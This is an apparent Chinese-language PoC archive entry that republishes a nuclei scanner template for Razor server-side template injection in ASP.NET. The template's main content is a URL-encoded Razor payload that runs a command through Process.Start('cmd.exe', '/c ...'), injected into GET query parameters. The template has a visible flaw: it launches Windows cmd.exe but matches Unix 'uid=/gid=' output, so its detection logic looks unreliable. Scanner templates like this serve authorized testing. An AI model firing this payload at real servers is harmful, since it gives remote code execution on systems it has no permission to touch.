---
title: 'razor-ssti: Razor - Server Side Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Razor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/razor-ssti.yaml
biupoc_url: https://poc.biu.life/ti/_sXdEd69oJ2C9r2b0-Y7uPTnSok1LobyDtnL82BeVlFRqzh9T0QMNh8Udgud62fjiwAtG7UOVSThqGrCZIcBBkuaXtDXu0Q
references:
- https://clement.notin.org/blog/2020/04/15/Server-Side-Template-Injection-(SSTI)-in-ASP.NET-Razor/
- https://www.schtech.co.uk/razor-pages-ssti-rce/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/razor-ssti.yaml
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://github.com/cnotin/RazorVulnerableApp
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/code-execution-via-ssti-asp-net-razor
- https://sourcery.ai/vulnerabilities/csharp-razor-template-injection-rce
- https://s4e.io/tools/razor-ssti-scanner
---

# razor-ssti: Razor - Server Side Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_sXdEd69oJ2C9r2b0-Y7uPTnSok1LobyDtnL82BeVlFRqzh9T0QMNh8Udgud62fjiwAtG7UOVSThqGrCZIcBBkuaXtDXu0Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Razor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Razor is a server-side templating engine for ASP.NET Core, it is a powerful template engine that can run pure C# code. It allows for server-side template injection by exploiting the Razor syntax.

## PoC

```yaml
id: razor-ssti

info:
  name: Razor - Server Side Template Injection
  author: ritikchaddha
  severity: high
  description: |
    Razor is a server-side templating engine for ASP.NET Core, it is a powerful template engine that can run pure C# code. It allows for server-side template injection by exploiting the Razor syntax.
  reference:
    - https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
  metadata:
    max-request: 1
  tags: razor,ssti,dast,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "@{string+x%3Dnull%3Bint[]l%3D{105%2C100}%3Bforeach(int+c+in+l){x%2B%3D((char)c).ToString()%3B}%3B}@System.Diagnostics.Process.Start(%22cmd.exe%22%2C+%22/c+%22+x)"

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: regex
        part: body
        regex:
          - "uid=[0-9]+.*gid=[0-9]+.*"
# digest: 4b0a00483046022100801004ad74088848bb2d0f0c58bfcbc03e0377e1c676abc2f1ffe6d26bf02696022100f8282e6099dc443b79b1edbe13e7c6f0ca7a1d0aeedd91ce8a33689751843e15:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_razor-ssti-razor-server-side-template-injection.yaml`](../../pocs/2025/2025_razor-ssti-razor-server-side-template-injection.yaml)


## 参考链接

- https://clement.notin.org/blog/2020/04/15/Server-Side-Template-Injection-(SSTI)-in-ASP.NET-Razor/
- https://www.schtech.co.uk/razor-pages-ssti-rce/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/razor-ssti.yaml
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://github.com/cnotin/RazorVulnerableApp
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/code-execution-via-ssti-asp-net-razor
- https://sourcery.ai/vulnerabilities/csharp-razor-template-injection-rce
- https://s4e.io/tools/razor-ssti-scanner
